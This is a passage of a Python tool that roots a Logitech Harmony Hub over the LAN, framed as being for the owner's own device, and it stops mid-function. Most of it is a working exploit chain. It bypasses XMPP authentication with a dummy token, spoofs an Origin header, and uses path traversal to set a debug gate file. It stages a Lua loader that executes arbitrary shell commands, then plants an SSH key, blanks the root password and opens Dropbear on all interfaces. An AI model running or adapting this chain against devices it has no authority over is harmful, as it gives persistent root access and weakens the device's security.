#!/usr/bin/env python3
"""Logitech Harmony Hub LAN Root & Persistence Tool (XMPP / WebSocket).

Permanently roots an owned stock Logitech Harmony Hub over LAN without USB:
- Targets the Harmony Pro 2400 (which has no USB gadget mode enabled in stock firmware)
  as well as standard Harmony Hubs reachable over Ethernet or Wi-Fi
- Uses the local XMPP service (port 5222) with local authentication bypass
- If XMPP is disabled, attempts to enable it via local WebSocket (port 8088)
- Arms the persistent /etc/tdeenable gate via harmony.log?put path traversal
- Stages a temporary Lua installer package using local JSON file transfer
- Installs MIPS Dropbear multi-call SSH server to /data/dropbearmulti
- Configures authorized_keys with your SSH public key (Ed25519)
- Configures /usr/sbin/dropbear wrapper and host keys
- Disables hardware watchdog (/etc/nowatchdog) and clears root password for serial console
- Starts Dropbear SSH server immediately on port 22
- Cleans up temporary installation staging files from the Hub
- Takes an automated stock backup of /cache and /data partitions over SSH
- Prepares the Hub for the modern Linux 6.18 upgrade via tools/install_kernel6.py

Usage:
    python tools/root_hub_lan.py <hub-ip>
    python tools/root_hub_lan.py 192.168.1.50 --pubkey ~/.ssh/id_ed25519.pub
    python tools/root_hub_lan.py 192.168.1.50 --no-backup --no-shell
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import html
import json
import os
import pathlib
import re
import shlex
import shutil
import socket
import struct
import subprocess
import sys
import tarfile
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass
from typing import Any
from xml.sax.saxutils import escape

SCRIPT_DIR = pathlib.Path(__file__).resolve().parent
REPO_DIR = SCRIPT_DIR.parent
BIN_DIR = SCRIPT_DIR / "bin"

# Integrate with harmony-hub-control SSH host key policy if available
try:
    if str(SCRIPT_DIR) not in sys.path:
        sys.path.append(str(SCRIPT_DIR))
    import ssh_hostkeys  # type: ignore
except ImportError:
    ssh_hostkeys = None
import backup_location  # noqa: E402  (next to this file, as ssh_hostkeys)
import backup_skip  # noqa: E402
import progress  # noqa: E402

# Decided by where this file is, once: tests move REPO_DIR to a temporary folder
RUNS_IN_PLACE = backup_location.runs_in_place(REPO_DIR)


def backup_folder() -> pathlib.Path:
    """backups/ of the checkout; installed elsewhere, or with HNG_BACKUP_DIR set, the folder
    tools/backup_location.py picks"""
    return backup_location.resolve(REPO_DIR / "backups", in_place=RUNS_IN_PLACE)


DEFAULT_XMPP_PORT = 5222
DEFAULT_HBUS_PORT = 8088
DEFAULT_SSH_PORT = 22
DEFAULT_DOMAIN = "svcs.myharmony.com"
DEFAULT_CHUNK_SIZE = 1000
XMPP_AUTOMATION_CONFIG_URI = "dynamite://HomeAutomationService/Config/"
LUA_CHUNK_SIZE = 512
ELF_MACHINES = {8: "MIPS", 40: "ARM"}

STAGER_LUA = r'''
module(..., package.seeall)

local STAGE = __STAGE_JSON__
local RESULT = STAGE .. "/result.json"
local moduleObj

local function new(self)
  local obj = {}
  setmetatable(obj, self)
  self.__index = self
  return obj
end

function instance(self)
  if not moduleObj then
    moduleObj = new(self)
  end
  return moduleObj
end

local function shellQuote(s)
  return "'" .. string.gsub(s, "'", "'\\''") .. "'"
end

local function dirname(path)
  return string.match(path, "^(.*)/[^/]+$") or "/"
end

local function mkdirp(path)
  os.execute("mkdir -p " .. shellQuote(path))
end

local function readAll(path)
  local f, err = io.open(path, "rb")
  if not f then error("read failed " .. path .. ": " .. tostring(err)) end
  local data = f:read("*a") or ""
  f:close()
  return data
end

local function writeAll(path, data)
  mkdirp(dirname(path))
  local f, err = io.open(path, "wb")
  if not f then error("write failed " .. path .. ": " .. tostring(err)) end
  f:write(data or "")
  f:close()
end

local function hexdecode(data)
  return (data or ""):gsub("..", function(cc)
    return string.char(tonumber(cc, 16))
  end)
end

local function saveResult(ok, errMsg)
  local escaped = string.gsub(tostring(errMsg or ""), '[\\"\n\r]', " ")
  local body = string.format('{"ok":%s,"updatedAt":%d,"error":"%s"}', ok and "true" or "false", os.time(), escaped)
  writeAll(RESULT, body)
end

local function install()
  local manifest = assert(loadfile(STAGE .. "/manifest.lua"))()
  local installed = {}

  for _, file in ipairs(manifest.files or {}) do
    local parts = {}
    for i = 1, tonumber(file.chunks or 0) do
      table.insert(parts, readAll(STAGE .. "/chunks/" .. file.id .. "." .. tostring(i)))
    end
    local data = hexdecode(table.concat(parts, ""))
    if tonumber(file.bytes or 0) ~= #data then
      error("size mismatch for " .. file.path .. ": got " .. tostring(#data))
    end
    if file.optional then
      local ok = pcall(writeAll, file.path, data)
      if ok then
        if file.mode and string.match(file.mode, "^[0-7][0-7][0-7]$") then
          os.execute("chmod " .. file.mode .. " " .. shellQuote(file.path))
        end
        table.insert(installed, file.path)
      end
    else
      writeAll(file.path, data)
      if file.mode and string.match(file.mode, "^[0-7][0-7][0-7]$") then
        os.execute("chmod " .. file.mode .. " " .. shellQuote(file.path))
      end
      table.insert(installed, file.path)
    end
  end

  for _, command in ipairs(manifest.commands or {}) do
    os.execute(command)
  end

  saveResult(true, "")
end

function discover(self)
  local ok, err = pcall(install)
  if not ok then
    saveResult(false, err)
    return {}
  end
  return {["rootssh"] = {id = "rootssh", type = "rootssh", name = "Root SSH"}}
end
'''


@dataclass
class XmppResponse:
    raw: str
    code: str
    error: str
    payload: str


def ssh_failure_text(e: Exception) -> str:
    """A failed ssh call in one line: a timeout names its limit, not the whole ssh command"""
    if isinstance(e, subprocess.TimeoutExpired):
        return f"timed out after {e.timeout:g} s"
    return str(e)


def recv_until(sock: socket.socket, needles: list[bytes], timeout: float = 10.0, limit: int = 2_000_000) -> str:
    end = time.time() + timeout
    chunks: list[bytes] = []
    data = b""
    while time.time() < end and len(data) < limit:
        try:
            chunk = sock.recv(16384)
        except socket.timeout:
            continue
        if not chunk:
            break
        chunks.append(chunk)
        data = b"".join(chunks)
        if any(needle in data for needle in needles):
            break
    return data.decode("utf-8", "replace")


def extract_attr(text: str, name: str) -> str:
    match = re.search(rf"{re.escape(name)}=['\"]([^'\"]*)['\"]", text)
    return html.unescape(match.group(1)) if match else ""


def extract_payload(text: str) -> str:
    cdata = re.search(r"<!\[CDATA\[(.*?)\]\]>", text, re.S)
    if cdata:
        return cdata.group(1)
    oa = re.search(r"<oa\b[^>]*>(.*?)</oa>", text, re.S)
    if oa:
        return html.unescape(oa.group(1))
    return ""


class XmppTransport:
    def __init__(self, host: str, port: int = DEFAULT_XMPP_PORT) -> None:
        self.host = host
        self.port = port
        self.sock: socket.socket | None = None
        self.counter = 0

    def __enter__(self) -> XmppTransport:
        self.open()
        return self

    def __exit__(self, exc_type: object, exc: object, tb: object) -> None:
        self.close()

    def open(self) -> None:
        stream = (
            "<stream:stream to='connect.logitech.com' xmlns='jabber:client' "
            "xmlns:stream='http://etherx.jabber.org/streams' version='1.0'>"
        )
        token = base64.b64encode(b"\x00harmony-root-tool\x00x").decode("ascii")
        sock = socket.create_connection((self.host, self.port), timeout=8)
        sock.settimeout(2.0)
        sock.sendall(stream.encode("utf-8"))
        recv_until(sock, [b"</stream:features>"], 4.0)
        auth = (
            "<auth xmlns='urn:ietf:params:xml:ns:xmpp-sasl' "
            f"mechanism='PLAIN'>{token}</auth>"
        )
        sock.sendall(auth.encode("utf-8"))
        auth_response = recv_until(sock, [b"success", b"failure"], 5.0)
        if "<success" not in auth_response:
            raise RuntimeError(f"XMPP authentication failed: {auth_response[:500]}")
        sock.sendall(stream.encode("utf-8"))
        recv_until(sock, [b"</stream:features>"], 4.0)
        self.sock = sock

    def close(self) -> None:
        if self.sock:
            try:
                self.sock.close()
            finally:
                self.sock = None

    def call(self, cmd: str, body: object | str = "", timeout: int = 20) -> XmppResponse:
        if not self.sock:
            raise RuntimeError("XMPP session is not open")
        self.counter += 1
        cmd_id = f"xr-{self.counter}-{int(time.time() * 1000)}"
        if isinstance(body, str):
            encoded = body
        else:
            encoded = json.dumps(body, separators=(",", ":"))
        stanza = (
            f"<iq type='get' id='{cmd_id}' from='harmony-root-tool'>"
            f"<oa xmlns='connect.logitech.com' mime='{escape(cmd)}'>{escape(encoded)}</oa>"
            "</iq>"
        )
        self.sock.sendall(stanza.encode("utf-8"))
        raw = recv_until(
            self.sock,
            [f"id='{cmd_id}'".encode("ascii"), f'id="{cmd_id}"'.encode("ascii"), b"</iq>"],
            timeout=timeout,
        )
        return XmppResponse(
            raw=raw,
            code=extract_attr(raw, "errorcode"),
            error=extract_attr(raw, "errorstring"),
            payload=extract_payload(raw),
        )


class HttpPostTransport:
    """Fallback HBUS transport over HTTP 8088 POST when XMPP 5222 is unavailable."""

    def __init__(self, host: str, port: int = DEFAULT_HBUS_PORT) -> None:
        self.host = host
        self.port = port
        self.counter = 0

    def __enter__(self) -> HttpPostTransport:
        return self

    def __exit__(self, exc_type: object, exc: object, tb: object) -> None:
        pass

    def open(self) -> None:
        pass

    def close(self) -> None:
        pass

    def call(self, cmd: str, body: object | str = "", timeout: int = 20) -> XmppResponse:
        self.counter += 1
        req_obj: dict[str, Any] = {"id": self.counter, "cmd": cmd, "timeout": timeout * 1000}
        if isinstance(body, dict):
            req_obj["params"] = body
        elif isinstance(body, str) and body and "=" in body:
            req_obj["params"] = dict(urllib.parse.parse_qsl(body))
        req = urllib.request.Request(
            f"http://{self.host}:{self.port}/",
            data=json.dumps(req_obj, separators=(",", ":")).encode("utf-8"),
            method="POST",
            headers={
                "Origin": "http://sl.dhg.myharmony.com",
                "Content-Type": "application/json",
                "Accept": "application/json",
            },
        )
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                text = resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            text = exc.read().decode("utf-8", "replace")
        except Exception as exc:
            return XmppResponse(raw="", code="", error=str(exc), payload="")
        parsed = parse_json_if_string(text)
        if isinstance(parsed, dict):
            data_val = parsed.get("data", "")
            payload = data_val if isinstance(data_val, str) else json.dumps(data_val, separators=(",", ":"))
            return XmppResponse(
                raw=text,
                code=str(parsed.get("code", "")),
                error=str(parsed.get("msg", "")),
                payload=payload,
            )
        return XmppResponse(raw=text, code="", error="", payload=text)


class WebSocketTransport:
    def __init__(self, host: str, hub_id: str, port: int = DEFAULT_HBUS_PORT, domain: str = DEFAULT_DOMAIN) -> None:
        self.host = host
        self.hub_id = hub_id
        self.port = port
        self.domain = domain

    @staticmethod
    def _frame(payload: bytes) -> bytes:
        mask = os.urandom(4)
        length = len(payload)
        if length < 126:
            header = struct.pack("!BB", 0x81, 0x80 | length)
        elif length < 65536:
            header = struct.pack("!BBH", 0x81, 0x80 | 126, length)
        else:
            header = struct.pack("!BBQ", 0x81, 0x80 | 127, length)
        return header + mask + bytes(byte ^ mask[i % 4] for i, byte in enumerate(payload))

    @staticmethod
    def _recv_exact(sock: socket.socket, size: int) -> bytes:
        out = b""
        while len(out) < size:
            chunk = sock.recv(size - len(out))
            if not chunk:
                break
            out += chunk
        return out

    def _recv_ws(self, sock: socket.socket, timeout: float) -> str:
        sock.settimeout(timeout)
        head = self._recv_exact(sock, 2)
        if len(head) < 2:
            return ""
        first, second = head
        length = second & 0x7F
        if length == 126:
            length = struct.unpack("!H", self._recv_exact(sock, 2))[0]
        elif length == 127:
            length = struct.unpack("!Q", self._recv_exact(sock, 8))[0]
        payload = self._recv_exact(sock, length)
        if second & 0x80:
            mask, payload = payload[:4], payload[4:]
            payload = bytes(byte ^ mask[i % 4] for i, byte in enumerate(payload))
        if first & 0x0F == 8:
            return ""
        return payload.decode("utf-8", "replace")

    def call(self, cmd: str, params: Any, timeout: int = 20) -> dict[str, Any]:
        call_id = f"xroot-{int(time.time() * 1000)}"
        body = {"hubId": self.hub_id, "timeout": timeout, "hbus": {"id": call_id, "cmd": cmd, "params": params}}
        key = base64.b64encode(os.urandom(16)).decode("ascii")
        request = (
            f"GET /?domain={self.domain}&hubId={self.hub_id} HTTP/1.1\r\n"
            f"Host: {self.host}:{self.port}\r\n"
            "Upgrade: websocket\r\n"
            "Connection: Upgrade\r\n"
            f"Sec-WebSocket-Key: {key}\r\n"
            "Sec-WebSocket-Version: 13\r\n\r\n"
        )
        with socket.create_connection((self.host, self.port), timeout=8) as sock:
            sock.sendall(request.encode("ascii"))
            headers = sock.recv(4096).decode("utf-8", "replace")
            if "101 Switching Protocols" not in headers:
                raise RuntimeError("WebSocket upgrade failed: " + headers[:500])
            sock.sendall(self._frame(json.dumps(body, separators=(",", ":")).encode("utf-8")))
            reply = self._recv_ws(sock, timeout + 8)
        if not reply:
            raise RuntimeError(f"empty WebSocket response for {cmd}")
        return json.loads(reply)


def check_tcp_port(ip: str, port: int, timeout_s: float = 1.5) -> bool:
    try:
        with socket.create_connection((ip, port), timeout=timeout_s):
            return True
    except OSError:
        return False


def wait_for_port(host: str, port: int, timeout_s: int = 60) -> bool:
    deadline = time.time() + timeout_s
    while time.time() < deadline:
        if check_tcp_port(host, port, 1.0):
            return True
        time.sleep(1.5)
    return False


def response_code(obj: Any) -> str:
    if isinstance(obj, dict):
        if "code" in obj:
            return str(obj["code"])
        for value in obj.values():
            c = response_code(value)
            if c:
                return c
    if isinstance(obj, list):
        for value in obj:
            c = response_code(value)
            if c:
                return c
    return ""


def response_data(obj: Any) -> Any:
    if isinstance(obj, dict):
        if "data" in obj and any(k in obj for k in ("code", "errorcode", "errorCode", "cmd", "command")):
            return obj["data"]
        for v in obj.values():
            found = response_data(v)
            if found is not None:
                return found
    if isinstance(obj, list):
        for v in obj:
            found = response_data(v)
            if found is not None:
                return found
    return None


def fmt_xmpp_resp(resp: XmppResponse) -> str:
    payload_preview = resp.payload.replace("\r", " ").replace("\n", " ")
    if len(payload_preview) > 160:
        payload_preview = payload_preview[:160] + "..."
    return f"code={resp.code or '?'} err={resp.error!r} payload={payload_preview!r}"


def parse_json_if_string(value: Any) -> Any:
    if not isinstance(value, str):
        return value
    try:
        return json.loads(value)
    except Exception:
        return value


def parse_sysinfo(value: Any) -> dict[str, Any]:
    parsed = parse_json_if_string(value)
    if isinstance(parsed, dict):
        return parsed
    if isinstance(parsed, str):
        result: dict[str, Any] = {}
        for item in re.split(r":(?=[A-Za-z0-9_]+=)", parsed.strip()):
            if "=" in item:
                k, v = item.split("=", 1)
                result[k.strip()] = v.strip()
        return result
    return {}


def extract_numeric_ids(text: str) -> list[str]:
    ids: list[str] = []

    def add(val: str) -> None:
        t = str(val).strip()
        if re.fullmatch(r"\d{4,}", t) and t not in ids:
            ids.append(t)

    for match in re.finditer(r'"?cloudAuth"?\s*[,=:]\s*"?([^"\n\r]+)', text, re.I):
        parts = [p.strip().strip('"') for p in match.group(1).split(';')]
        if len(parts) >= 3:
            add(parts[2])
        if len(parts) >= 2:
            add(parts[1])

    patterns = [
        r'"(?:activeRemoteId|remoteId|hubId|globalRemoteId)"\s*:\s*"?(\d{4,})"?',
        r'\b(?:activeRemoteId|remoteId|hubId|globalRemoteId)\s*[,=:]\s*"?(\d{4,})"?',
        r'req:[^:\s]+:(\d{4,})',
        r'(\d{6,})Harmony\+Hub',
    ]
    for pattern in patterns:
        for m in re.finditer(pattern, text, re.I):
            add(m.group(1))
    return ids


def discover_hub_ids_http(host: str, port: int = DEFAULT_HBUS_PORT) -> list[str]:
    probes = [
        {"id": 1, "cmd": "setup.account?getProvisionInfo", "timeout": 10000},
        {"id": 2, "cmd": "vnd.logitech.setup/vnd.logitech.account?getProvisionInfo", "timeout": 10000},
        {"id": 3, "cmd": "connect.sysinfo?get", "timeout": 10000},
        {"id": 4, "cmd": "setup.account?getGlobalRemote", "timeout": 10000},
    ]
    ids: list[str] = []
    for body in probes:
        req = urllib.request.Request(
            f"http://{host}:{port}/",
            data=json.dumps(body, separators=(",", ":")).encode("utf-8"),
            method="POST",
            headers={
                "Origin": "http://sl.dhg.myharmony.com",
                "Content-Type": "application/json",
                "Accept": "application/json",
            },
        )
        try:
            with urllib.request.urlopen(req, timeout=6) as resp:
                text = resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            text = exc.read().decode("utf-8", "replace")
        except Exception:
            continue
        for val in extract_numeric_ids(text):
            if val not in ids:
                ids.append(val)
    return ids


def provision_mode2_http(host: str, port: int = DEFAULT_HBUS_PORT, hub_id: str = "90000001") -> list[str]:
    """Provision an unprovisioned Hub in offline mode=2 over HTTP 8088 (keeps cloudAuth=nil)."""
    body = {
        "id": 1,
        "cmd": "setup.account?provision",
        "params": {
            "provisionInfo": {
                "mode": 2,
                "authToken": "local-root",
                "accountId": "1",
                "activeRemoteId": hub_id,
                "name": "root-tool",
                "susChannel": "0",
                "language": "en",
            }
        },
        "timeout": 10000,
    }
    req = urllib.request.Request(
        f"http://{host}:{port}/",
        data=json.dumps(body, separators=(",", ":")).encode("utf-8"),
        method="POST",
        headers={
            "Origin": "http://sl.dhg.myharmony.com",
            "Content-Type": "application/json",
            "Accept": "application/json",
        },
    )
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            text = resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        text = exc.read().decode("utf-8", "replace")
    except Exception as exc:
        print(f"[-] HTTP 8088 mode=2 provision failed: {exc}")
        return []
    ids = discover_hub_ids_http(host, port)
    if ids:
        return ids
    if '"200"' in text or ":200" in text:
        return [hub_id]
    return []


def enable_xmpp_via_websocket(host: str, hbus_port: int, domain: str, hub_ids: list[str], xmpp_port: int, wait_s: int = 60) -> bool:
    if check_tcp_port(host, xmpp_port, 1.5):
        return True
    if not hub_ids:
        hub_ids = discover_hub_ids_http(host, hbus_port)
    if not hub_ids:
        print("[*] No Hub ID found (unprovisioned Hub); provisioning offline mode=2 via HTTP 8088...")
        hub_ids = provision_mode2_http(host, hbus_port)
    if not hub_ids:
        print("[-] Could not find Hub ID to enable XMPP over WebSocket port 8088.")
        return False

    for hub_id in hub_ids:
        print(f"[*] Attempting to enable XMPP via WebSocket 8088 using Hub ID {hub_id}...")
        try:
            ws = WebSocketTransport(host, hub_id, hbus_port, domain)
            get_resp = ws.call("proxy.resource?get", {"uri": XMPP_AUTOMATION_CONFIG_URI}, 20)
            data = parse_json_if_string(response_data(get_resp))
            resource = parse_json_if_string(data.get("resource")) if isinstance(data, dict) else None
            if not isinstance(resource, dict):
                continue
            resource["enableXMPP"] = 1
            params: dict[str, Any] = {"uri": XMPP_AUTOMATION_CONFIG_URI, "resource": resource}
            if data.get("hetag"):
                params["hetag"] = data["hetag"]
            elif data.get("heTag"):
                params["hetag"] = data["heTag"]
            ws.call("proxy.resource?put", params, 30)
            print(f"[*] Waiting up to {wait_s}s for XMPP port {xmpp_port} to open...")
            if wait_for_port(host, xmpp_port, wait_s):
                print("[+] XMPP service opened successfully on port 5222!")
                return True
        except Exception as e:
            print(f"[-] WebSocket attempt failed with Hub ID {hub_id}: {e}")
            continue
    return False


def cache_traversal_path(abs_path: str) -> str:
    return ".." + abs_path


def data_traversal_path(abs_path: str) -> str:
    return "../.." + abs_path


def build_stager_lua(stage_path: str) -> str:
    return STAGER_LUA.replace("__STAGE_JSON__", json.dumps(stage_path))


def build_loader_lua(stage_path: str) -> str:
    return f'''local n = ...
module(...,package.seeall)
local S={json.dumps(stage_path)}
local done=false
local function r(p)
  local f,e=io.open(p,"rb")
  if not f then error("read "..p..": "..tostring(e)) end
  local d=f:read("*a") or ""
  f:close()
  return d
end
local function L()
  if done then return package.loaded[n] end
  local t={{}}
  local c=tonumber(r(S.."/loader.count"))
  for i=1,c do t[#t+1]=r(S.."/loader."..tostring(i)) end
  local f,e=loadstring(table.concat(t,""))
  if not f then error(e) end
  f(n,package.seeall)
  done=true
  return package.loaded[n]
end
function instance(self)
  local m=L()
  return m.instance(m)
end
function discover(self)
  local m=L()
  return m.discover(m)
end
'''


def split_text(text: str, chunk_size: int) -> list[str]:
    return [text[i:i + chunk_size] for i in range(0, len(text), chunk_size)]


def elf_machine(path: pathlib.Path) -> tuple[int, str] | None:
    header = path.read_bytes()[:20]
    if len(header) < 20 or header[:4] != b"\x7fELF":
        return None
    endian = "<" if header[5] == 1 else ">" if header[5] == 2 else ""
    if not endian:
        return None
    machine = struct.unpack(endian + "H", header[18:20])[0]
    return machine, ELF_MACHINES.get(machine, f"unknown-{machine}")


def find_dropbear_binary(custom_path: str | None = None) -> pathlib.Path:
    if custom_path:
        p = pathlib.Path(custom_path).expanduser().resolve()
        if p.is_file():
            return p
        raise FileNotFoundError(f"Specified Dropbear binary not found: {custom_path}")

    candidates = [
        BIN_DIR / "dropbearmulti_mips",
        BIN_DIR / "dropbearmulti",
        REPO_DIR / "tools" / "bin" / "dropbearmulti_mips",
        REPO_DIR / "tools" / "bin" / "dropbearmulti",
        REPO_DIR / "payload" / "bin" / "dropbearmulti",
        REPO_DIR / "bin" / "dropbearmulti",
        SCRIPT_DIR / "dropbearmulti_mips",
        SCRIPT_DIR / "dropbearmulti",
    ]
    for c in candidates:
        if c.is_file():
            return c
    raise FileNotFoundError(
        "MIPS Dropbear binary missing. Please specify --dropbear-binary <path> or place "
        "dropbearmulti_mips in tools/bin/."
    )


# The BusyBox for a stock Hub: tools/bin/busybox of the release bundle, payload/bin/busybox_stock of
# a git checkout (TOOLCHAIN_VER=2017.05 LINK=static ./build/build_busybox.sh mips). The 2026.08-1
# build (payload/bin/busybox) needs statx and the 64-bit time calls, which 2.6.31 does not have.
STOCK_BUSYBOX_HINT = ("tools/bin/busybox of the release bundle; in a git checkout build it with "
                      "TOOLCHAIN_VER=2017.05 LINK=static ./build/build_busybox.sh mips (payload/bin/busybox_stock)")
# Run on the Hub with the BusyBox's path in front: its tar must read a file
STOCK_BUSYBOX_PROBE = "tar -cf - /etc/passwd >/dev/null 2>&1"


def find_busybox_binary() -> pathlib.Path | None:
    candidates = [
        BIN_DIR / "busybox",
        REPO_DIR / "tools" / "bin" / "busybox",
        REPO_DIR / "payload" / "bin" / "busybox_stock",
        REPO_DIR / "bin" / "busybox",
        SCRIPT_DIR / "busybox",
    ]
    for c in candidates:
        if c.is_file():
            return c
    return None


def resolve_ssh_key(pubkey_path: str | None = None, generate: bool = True) -> tuple[pathlib.Path, pathlib.Path, str]:
    """The owner key (--pubkey, else ~/.ssh/harmony_owner_ed25519), generated when missing unless
    generate=False (--backup-only: a new key cannot log in to a Hub rooted earlier)."""
    ssh_dir = pathlib.Path.home() / ".ssh"
    ssh_dir.mkdir(parents=True, exist_ok=True)

    if pubkey_path:
        pub = pathlib.Path(pubkey_path).expanduser().resolve()
        if not pub.is_file():
            raise FileNotFoundError(f"Specified pubkey not found: {pubkey_path}")
        priv = pub.with_suffix("") if pub.suffix == ".pub" else pub.with_name(pub.name + ".priv")
        pub_text = pub.read_text(encoding="utf-8").strip()
        return priv, pub, pub_text

    # Default Harmony owner key
    priv = ssh_dir / "harmony_owner_ed25519"
    pub = ssh_dir / "harmony_owner_ed25519.pub"

    if priv.is_file() and pub.is_file():
        pub_text = pub.read_text(encoding="utf-8").strip()
        return priv, pub, pub_text

    if priv.is_file() and not pub.is_file():
        pub_text = subprocess.check_output(["ssh-keygen", "-y", "-f", str(priv)], text=True).strip()
        pub.write_text(pub_text + "\n", encoding="utf-8")
        return priv, pub, pub_text

    if not generate:
        raise FileNotFoundError(f"no owner key {priv} here: pass the key the Hub was rooted with (--pubkey)")
    print(f"[*] Generating new Ed25519 owner keypair at {priv}...")
    subprocess.run(
        ["ssh-keygen", "-t", "ed25519", "-f", str(priv), "-N", "", "-C", "harmony-hub-owner"],
        check=True,
    )
    pub_text = pub.read_text(encoding="utf-8").strip()
    return priv, pub, pub_text


def build_payload(dropbearmulti_path: pathlib.Path, pubkey_text: str, chunk_size: int = DEFAULT_CHUNK_SIZE) -> tuple[dict[str, Any], dict[str, str]]:
    dbmulti = dropbearmulti_path.read_bytes()
    dropbear_wrapper = b'#!/bin/sh\nexec /data/dropbearmulti dropbear -s -g -D /data/dropbear -r /data/dropbear/dropbear_ed25519_host_key "$@"\n'
    pubkey_bytes = pubkey_text.strip().encode("ascii") + b"\n"

    files = [
        ("f1", "/data/dropbearmulti", "755", dbmulti, False),
        ("f2", "/data/dropbear/authorized_keys", "600", pubkey_bytes, False),
        ("f3", "/usr/sbin/dropbear", "755", dropbear_wrapper, True),
        ("f4", "/etc/dropbear/authorized_keys", "600", pubkey_bytes, True),
        ("f5", "/etc/tdeenable", "644", b"1\n", True),
    ]

    manifest: dict[str, Any] = {
        "version": "harmony-ng-lan-root",
        "files": [],
        "commands": [
            "mkdir -p /data/dropbear && chmod 700 /data/dropbear",
            "chmod 755 /data/dropbearmulti && chmod 600 /data/dropbear/authorized_keys",
            "[ -f /data/dropbear/dropbear_ed25519_host_key ] || /data/dropbearmulti dropbearkey -t ed25519 -f /data/dropbear/dropbear_ed25519_host_key",
            "mkdir -p /etc/dropbear /root/.ssh /home/root/.ssh 2>/dev/null || true",
            "cp /data/dropbear/authorized_keys /root/.ssh/authorized_keys 2>/dev/null || true",
            "cp /data/dropbear/authorized_keys /home/root/.ssh/authorized_keys 2>/dev/null || true",
            "chmod 700 /root /root/.ssh /home/root /home/root/.ssh 2>/dev/null || true",
            "chmod 600 /etc/dropbear/authorized_keys /root/.ssh/authorized_keys /home/root/.ssh/authorized_keys 2>/dev/null || true",
            "sed -i 's/^root:[^:]*:/root::/' /etc/passwd 2>/dev/null || true",
            "touch /etc/nowatchdog && chmod 644 /etc/nowatchdog 2>/dev/null || true",
            "chmod 755 /usr/sbin/dropbear 2>/dev/null || true",
            "ln -sf /data/dropbearmulti /usr/sbin/dropbearkey 2>/dev/null || true",
            "ln -sf /data/dropbearmulti /usr/sbin/scp 2>/dev/null || true",
            "([ -f /etc/dropbear/dropbear_ed25519_host_key ] || cp /data/dropbear/dropbear_ed25519_host_key /etc/dropbear/dropbear_ed25519_host_key) 2>/dev/null || true",
            "killall dropbear 2>/dev/null || true",
            "/data/dropbearmulti dropbear -s -g -D /data/dropbear -r /data/dropbear/dropbear_ed25519_host_key -p 0.0.0.0:22",
        ],
    }

    chunks: dict[str, str] = {}
    for ident, remote_path, mode, data, optional in files:
        encoded = data.hex()
        parts = [encoded[i:i + chunk_size] for i in range(0, len(encoded), chunk_size)]
        for idx, part in enumerate(parts, 1):
            chunks[f"{ident}.{idx}"] = part
        manifest["files"].append({
            "id": ident,
            "path": remote_path,
            "mode": mode,
            "optional": optional,
            "bytes": len(data),
            "sha256": hashlib.sha256(data).hexdigest(),
            "chunks": len(parts),
        })

    return manifest, chunks


def build_manifest_lua(manifest: dict[str, Any]) -> str:
    """Serialize manifest as a standalone Lua table so STAGER_LUA needs no json module."""
    file_entries = []
    for f in manifest.get("files", []):
        file_entries.append(
            "{"
            f"id={json.dumps(f['id'])},"
            f"path={json.dumps(f['path'])},"
            f"mode={json.dumps(f['mode'])},"
            f"optional={'true' if f.get('optional') else 'false'},"
            f"bytes={int(f['bytes'])},"
            f"chunks={int(f['chunks'])}"
            "}"
        )
    cmd_entries = [json.dumps(c) for c in manifest.get("commands", [])]
    return (
        "return {\n"
        f"  version={json.dumps(manifest.get('version', ''))},\n"
        f"  files={{{','.join(file_entries)}}},\n"
        f"  commands={{{','.join(cmd_entries)}}}\n"
        "}\n"
    )


def busybox_runs(target: str, ssh_opts: list[str], bb_bin: str, quiet: bool = False) -> bool:
    """Whether BusyBox at bb_bin on the Hub can read a file with tar (a build for the Linux 6.18
    system cannot on the stock kernel); an ssh that does not answer is a failed check"""
    try:
        res = subprocess.run(["ssh"] + ssh_opts + [target, f"{bb_bin} {STOCK_BUSYBOX_PROBE}"],
                             capture_output=True, timeout=60)
    except (subprocess.TimeoutExpired, OSError) as e:
        print(f"[-] The check of {bb_bin} on the Hub did not complete: {ssh_failure_text(e)}")
        return False
    if res.returncode == 0:
        return True
    if not quiet:
        print(f"[-] {bb_bin} does not run on this Hub (its tar cannot read a file): it is not a BusyBox for the "
              f"stock kernel. Use {STOCK_BUSYBOX_HINT}.")
    return False


def cleanup_tmp_busybox(target: str, ssh_opts: list[str]) -> None:
    """Removes /tmp/busybox on the Hub; an ssh that does not answer is no error here"""
    try:
        subprocess.run(["ssh"] + ssh_opts + [target, "rm -f /tmp/busybox"], stdin=subprocess.DEVNULL,
                       capture_output=True, timeout=15)
    except (subprocess.SubprocessError, OSError):
        pass


def stage_stock_busybox(target: str, ssh_opts: list[str], hub_bb: str) -> tuple[str, bool] | None:
    """hub_bb when it passes the check, otherwise the local stock build staged to /tmp/busybox and
    checked (a failing copy on the Hub never blocks a good local one); (path, staged here) or
    None, having said why. The same rule as tools/root_hub_usb.py (this file stands alone)."""
    if hub_bb:
        if busybox_runs(target, ssh_opts, hub_bb, quiet=True):
            return hub_bb, False
        print(f"[-] {hub_bb} on the Hub does not run on this kernel (its tar cannot read a file): "
              "staging the local stock BusyBox instead.")
    local_bb = find_busybox_binary()
    if not local_bb:
        print(f"[-] No BusyBox for the stock Hub found locally. It is {STOCK_BUSYBOX_HINT}.")
        return None
    print(f"[*] Staging temporary BusyBox ({local_bb.stat().st_size:,} bytes) to Hub /tmp/busybox...")
    try:
        if ssh_hostkeys:
            ssh_hostkeys.stage_busybox(["ssh", *ssh_opts, target], local_bb, "/tmp/busybox", timeout=120, check=True)
        else:
            subprocess.run(["ssh"] + ssh_opts + [target, "cat > /tmp/busybox && chmod 755 /tmp/busybox"],
                           input=local_bb.read_bytes(), check=True, timeout=120)
    except Exception as e:
        print(f"[-] Failed to stage BusyBox on Hub: {ssh_failure_text(e)}")
        return None
    if not busybox_runs(target, ssh_opts, "/tmp/busybox"):
        cleanup_tmp_busybox(target, ssh_opts)
        return None
    print("[+] Staged /tmp/busybox successfully.")
    return "/tmp/busybox", True


def no_stock_backup_warning(host: str, pubkey: str | None = None) -> str:
    """The end warning; the --backup-only command names the key the Hub was rooted with when one
    was given (the default key may be another one, which the Hub refuses)"""
    key = f" --pubkey {shlex.quote(str(pubkey))}" if pubkey else ""
